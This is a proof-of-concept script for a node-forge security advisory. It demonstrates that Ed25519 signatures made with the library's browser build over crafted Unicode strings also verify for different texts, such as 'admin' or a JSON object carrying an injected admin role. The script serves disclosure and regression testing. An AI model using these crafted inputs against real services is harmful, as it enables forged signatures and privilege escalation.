// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-v3vf-h8hh-9hjq
//
// Bhabani Sankar Das (@007bsd)
//
// Regression tests: tests/unit/ed25519.js.
//
// Run: node tests/pocs/ghsa-v3vf-h8hh-9hjq.js

// Uses the browser bundle; run `npm run build` first.
'use strict';
const fs = require('fs');
const vm = require('vm');
const crypto = require('crypto');

const ctx = {navigator: {userAgent: 'vm', hardwareConcurrency: 1}};
ctx.window = ctx; ctx.self = ctx;
vm.createContext(ctx);
vm.runInContext(fs.readFileSync(
  require.resolve('../../dist/forge.min.js'), 'utf8'), ctx);
const browserForge = ctx.forge;   // browser build, no Buffer
const nodeForge = require('../..'); // Node build, Buffer present
console.log('node-forge', require('../../package.json').version,
  '| typeof Buffer in page:', vm.runInContext('typeof Buffer', ctx));

// RFC 8032 test vector 1 secret key (public test key)
const seed = Buffer.from(
  '9d61b19deffd5a60ba844af492ec2cc44449c5697b326919703bac031cae7f60',
  'hex').toString('binary');
const kb = browserForge.pki.ed25519.generateKeyPair({seed});
const kn = nodeForge.pki.ed25519.generateKeyPair({seed});
const pub = crypto.createPublicKey({format: 'der', type: 'spki', key:
  Buffer.concat([Buffer.from('302a300506032b6570032100', 'hex'),
    Buffer.from(kb.publicKey)])});
const ref = (sig, text) =>
  crypto.verify(null, Buffer.from(text, 'utf8'), pub, Buffer.from(sig));
const esc = s => JSON.stringify(s).replace(/[\^@-\uffff]/g,
  c => '\\u' + c.charCodeAt(0).toString(16).padStart(4, '0'));

const cases = [
  ['name=adm\u0169n', 'name=admin'],
  ['{"role":"user","note":"x\u0122,\u0122role\u0122:\u0122admin"}',
    '{"role":"user","note":"x","role":"admin"}'],
  ['caf\u00e9', null],
  ['name=admin', null], // ASCII control
];
for(const [signed, other] of cases) {
  const sigB = browserForge.pki.ed25519.sign(
    {message: signed, encoding: 'utf8', privateKey: kb.privateKey});
  const sigN = nodeForge.pki.ed25519.sign(
    {message: signed, encoding: 'utf8', privateKey: kn.privateKey});
  console.log('\nsigned text:', esc(signed));
  console.log('  node:crypto verify(browser sig, signed text):', ref(sigB, signed));
  console.log('  node:crypto verify(Node-build sig, signed text):', ref(sigN, signed));
  if(other !== null) {
    console.log('  other text:', esc(other));
    console.log('  node:crypto verify(browser sig, other text):', ref(sigB, other));
    console.log('  forge browser verify(browser sig, other text):',
      browserForge.pki.ed25519.verify({message: other, encoding: 'utf8',
        signature: sigB, publicKey: kb.publicKey}));
    console.log('  node:crypto verify(Node-build sig, other text):', ref(sigN, other));
    if(other[0] === '{') {
      console.log('  JSON.parse(other text).role =', JSON.parse(other).role);
    }
  }
}
